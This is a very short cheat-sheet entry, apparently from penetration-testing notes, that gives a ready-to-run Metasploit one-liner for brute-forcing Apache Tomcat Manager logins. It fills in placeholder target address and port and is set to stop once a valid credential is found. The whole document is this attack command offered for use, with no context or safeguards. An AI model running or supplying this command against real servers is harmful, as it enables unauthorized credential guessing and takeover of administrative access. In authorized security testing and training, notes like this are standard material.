Brute force attack tomcat via msf:
``` bash
msfconsole q -x "use auxiliary/scanner/http/tomcat_mgr_login; set Stop_ON_SUCCESS true;set RHOST <Remote_IP>; set RPORT <PORT>; set STOP_ON_SUCCESS true; exploit"
```